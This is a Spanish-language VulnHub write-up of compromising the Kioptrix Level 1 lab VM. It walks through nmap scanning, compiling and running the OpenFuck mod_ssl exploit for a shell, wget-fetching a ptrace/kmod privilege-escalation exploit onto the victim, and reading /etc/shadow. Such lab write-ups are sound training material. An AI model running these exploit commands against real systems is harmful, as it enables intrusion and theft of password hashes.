# Kioptrix: Level 1 — VulnHub Writeup

**Máquina:** Kioptrix: Level 1 (#1)
**Autor:** Kioptrix
**Plataforma:** [VulnHub](https://www.vulnhub.com/entry/kioptrix-level-1-1,22/)
**Dificultad:** Beginner/Easy
**Objetivo:** Obtener acceso root

> ⚠️ Este informe documenta un ejercicio realizado en un entorno de laboratorio aislado (VirtualBox, red *host-only*) con fines exclusivamente educativos. Las técnicas descritas solo deben aplicarse sobre sistemas propios o con autorización explícita.

---

## 1. Entorno de laboratorio

- **Atacante:** Parrot OS (VirtualBox, adaptador solo-anfitrión, IP `192.168.56.105`)
- **Víctima:** Kioptrix Level 1 (Red Hat Linux 7.2, kernel 2.4.x), formato VMware (`.vmdk`)
- **Red:** `192.168.56.0/24` (host-only), aislada de la red real

### Notas de montaje de la VM

Esta máquina se distribuye como archivos sueltos de VMware (`.vmdk`, `.vmx`, `.nvram`), no como `.ova`. Para funcionar correctamente en VirtualBox moderno fue necesario:

- Crear la VM manualmente, adjuntando el `.vmdk` como disco existente.
- **Adjuntar el disco específicamente en "IDE Primario Maestro"** (no en controlador SATA): el kernel de 2.4.x de esta VM solo reconoce discos IDE (`/dev/hda`) y entra en *kernel panic* (`No init found`) si el disco queda en SATA.
- **Cambiar el tipo de adaptador de red a "PCnet-FAST III (Am79C973)"**: el tipo de NIC por defecto (Intel PRO/1000) no tenía driver reconocido por este kernel, impidiendo que la máquina obtuviera IP por DHCP.

---

## 2. Reconocimiento

### 2.1 Descubrimiento de host

```bash
sudo nmap -sn 192.168.56.0/24
# -sn: solo descubre hosts activos (ping scan), sin escanear puertos
```

Se identificó el objetivo en `192.168.56.107`.

### 2.2 Escaneo de puertos y servicios

```bash
sudo nmap -sV -p- 192.168.56.107
# -sV: detecta versión de los servicios, -p-: escanea los 65535 puertos
```

**Resultado:**

```
PORT      STATE SERVICE     VERSION
22/tcp    open  ssh         OpenSSH 2.9p2 (protocol 1.99)
80/tcp    open  http        Apache httpd 1.3.20 ((Unix) (Red-Hat/Linux) mod_ssl/2.8.4 OpenSSL/0.9.6b)
111/tcp   open  rpcbind     2 (RPC #100000)
139/tcp   open  netbios-ssn Samba smbd (workgroup: MYGROUP)
443/tcp   open  ssl/https   Apache/1.3.20 (Unix) (Red-Hat/Linux) mod_ssl/2.8.4 OpenSSL/0.9.6b
32768/tcp open  status      1 (RPC #100024)
```

Dos vectores de explotación evidentes por versión:
- **Samba 2.2.x** (puerto 139) → vulnerable a `trans2open` (CVE-2003-0201)
- **Apache + mod_ssl/OpenSSL** (puerto 443) → vulnerable al desbordamiento de buffer conocido como **"OpenFuck"** (CVE-2002-0082)

---

## 3. Intento 1: Samba trans2open (descartado)

```
msfconsole
search samba trans2open          # busca módulos relacionados con la vulnerabilidad
use exploit/linux/samba/trans2open   # selecciona el módulo para Linux
set RHOSTS 192.168.56.107        # IP de la víctima
set LHOST 192.168.56.105         # IP de Parrot, para recibir la conexión reversa
run
```

El módulo de Metasploit realiza fuerza bruta sobre direcciones de retorno en memoria (`0xbffffdfc`, `0xbffffcfc`, ...). Tras más de 25 minutos recorriendo el rango sin obtener una sesión estable, se concluyó que el *return address* correcto de esta compilación específica estaba fuera del rango que el módulo prueba, un problema conocido de este exploit contra esta máquina. Se abortó el intento (`Ctrl+C`).

---

## 4. Intento 2: mod_ssl / OpenSSL "OpenFuck" (exitoso)

### 4.1 Localización del exploit

```bash
searchsploit mod_ssl
# busca en la base de datos local de Exploit-DB exploits relacionados con mod_ssl
```

```
Apache mod_ssl < 2.8.7 OpenSSL - 'OpenFuckV2.c' Remote Buffer Overflow (2)  | unix/remote/47080.c
```

```bash
mkdir ~/kioptrix1 && cd ~/kioptrix1
# crea una carpeta de trabajo para esta máquina y entra en ella
searchsploit -m unix/remote/47080.c
# -m: copia ("mirror") el exploit encontrado a la carpeta actual, en vez de solo mostrarlo
```

### 4.2 Identificación del offset correcto

El exploit requiere indicar, mediante un índice numérico en hexadecimal, la combinación exacta de distribución y versión de Apache del objetivo. Se localizó dentro del propio código fuente la entrada correspondiente a la víctima (`Red Hat Linux 7.2`, `Apache 1.3.20`):

```bash
grep -n '^{"' 47080.c | nl
# grep -n: extrae las líneas del arreglo de arquitecturas con su número de línea en el archivo
# nl: numera cada coincidencia en orden secuencial (1, 2, 3...), que equivale a su posición en el arreglo
```

```
107  150:{"RedHat Linux 7.2 (apache-1.3.20-16)1",0x080994e5},
108  151:{"RedHat Linux 7.2 (apache-1.3.20-16)2",0x080994d4},
```

Como el arreglo en C inicia en el índice 0, estas entradas corresponden a los índices **106** (`0x6a`) y **107** (`0x6b`). El propio binario, al ejecutarse sin argumentos válidos, confirmó el mapeo completo de offsets.

### 4.3 Compilación

```bash
sudo apt install libssl-dev -y
# instala las cabeceras de desarrollo de OpenSSL, necesarias para compilar código que usa sus funciones
gcc -o OpenFuck 47080.c -lcrypto
# gcc: compilador de C | -o OpenFuck: nombra el ejecutable de salida | 47080.c: código fuente a compilar
# -lcrypto: enlaza la librería criptográfica de OpenSSL (RC4, MD5, RSA) que el exploit necesita
```

La compilación generó únicamente advertencias de funciones obsoletas (`RC4`, `MD5_Init`, `RSA_public_encrypt`, etc., deprecadas desde OpenSSL 3.0), sin errores, el binario se generó correctamente pese a ejecutarse sobre un sistema con OpenSSL moderno.

### 4.4 Ejecución

```bash
./OpenFuck 0x6b 192.168.56.107 443 -c 50
# 0x6b: offset identificado para RedHat 7.2 + Apache 1.3.20 | 443: puerto SSL | -c 50: número de conexiones a abrir
```

**Resultado:**

```
Ready to send shellcode
Spawning shell...
bash: no job control in this shell
bash-2.05$ whoami
apache
```

Acceso inicial obtenido como el usuario `apache` (uid=48).

---

## 5. Escalada de privilegios ptrace/kmod (CVE-2003-0127)

El propio exploit `OpenFuck` intenta automáticamente, tras obtener shell, descargar y ejecutar un exploit adicional de escalada de privilegios (`ptrace-kmod.c`) desde internet. Al estar la víctima en una red aislada sin salida a internet, esta descarga automática falló (`Host not found`), por lo que se realizó manualmente:

### 5.1 Localización y transferencia del exploit

```bash
searchsploit ptrace kmod
# busca en la base local un exploit de escalada de privilegios relacionado con ptrace/kmod
```

```
Linux Kernel 2.2.x/2.4.x (RedHat) - 'ptrace/kmod' Local Privilege Escalation | linux/local/3.c
```

```bash
cp /usr/share/exploitdb/exploits/linux/local/3.c ~/kioptrix1/ptrace-kmod.c
# copia el exploit a la carpeta de trabajo, renombrándolo para mayor claridad
cd ~/kioptrix1
python3 -m http.server 8000
# levanta un servidor web simple en el puerto 8000, sirviendo los archivos de la carpeta actual
```

Desde la shell obtenida en la víctima:

```bash
wget http://192.168.56.105:8000/ptrace-kmod.c
# descarga el exploit desde el servidor web temporal levantado en Parrot
```

### 5.2 Compilación y ejecución en la víctima

```bash
gcc -o ptrace-kmod ptrace-kmod.c
# compila el exploit directamente en la víctima (debe ejecutarse ahí)
./ptrace-kmod
# ejecuta el exploit de escalada de privilegios
```

**Resultado:**

```
[+] Attached to 7129
[+] Waiting for signal
[+] Signal caught
[+] Shellcode placed at 0x4001189d
[+] Now wait for suid shell...
```

Confirmación de acceso root:

```
whoami
root
id
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel)
```

---

## 6. Prueba de acceso root

```bash
cat /etc/shadow
# archivo legible solo por root; contiene los hashes de contraseñas de todos los usuarios del sistema
```

Acceso confirmado a los hashes de todos los usuarios del sistema, incluyendo cuentas adicionales `john` y `harold`, archivo legible exclusivamente por root.

> Nota: esta máquina no incluye un archivo de "flag" formal; el objetivo declarado por el autor es únicamente la obtención de acceso root.

---

## 7. Resumen del camino de ataque

| Paso | Técnica |
|---|---|
| 1 | Ajustes de compatibilidad de VM (IDE + PCnet) para arrancar correctamente |
| 2 | Reconocimiento de red (`nmap -sn`) |
| 3 | Escaneo de servicios (`nmap -sV -p-`) |
| 4 | Intento descartado: Samba trans2open (fuerza bruta sin éxito) |
| 5 | Identificación manual del offset correcto en el exploit mod_ssl |
| 6 | Compilación del exploit "OpenFuck" (CVE-2002-0082) sobre OpenSSL moderno |
| 7 | Acceso inicial como `apache` vía desbordamiento de buffer en mod_ssl |
| 8 | Transferencia manual del exploit ptrace/kmod (sin depender de internet en la víctima) |
| 9 | Escalada a root vía condición de carrera del kernel (CVE-2003-0127) |

## 8. Lecciones aprendidas

- Las VMs antiguas distribuidas en formato VMware nativo (`.vmdk`/`.vmx`) suelen requerir ajustes manuales de hardware virtual (controlador IDE, tipo de NIC) para funcionar en versiones modernas de VirtualBox.
- Los exploits históricos compilan frecuentemente con advertencias (no errores) contra librerías modernas gracias a que las distros mantienen compatibilidad retroactiva en symbols deprecados, es importante diferenciar `warning` de `error` antes de descartar un exploit como "no funcional".
- Cuando un exploit automatizado (como OpenFuck) intenta una segunda etapa de post-explotación vía descarga de internet, en un entorno de laboratorio aislado es necesario replicar ese paso manualmente (servidor HTTP local + transferencia directa).
- **CVE-2002-0082** (mod_ssl/OpenSSL) y **CVE-2003-0127** (ptrace/kmod) son vulnerabilidades históricas que ilustran por qué mantener actualizado el software de servidor y el kernel es crítico: ambas permiten compromiso remoto y escalada total con herramientas públicas desde hace más de dos décadas.

---

*Informe realizado con fines educativos como parte de práctica personal en pentesting con VulnHub.*
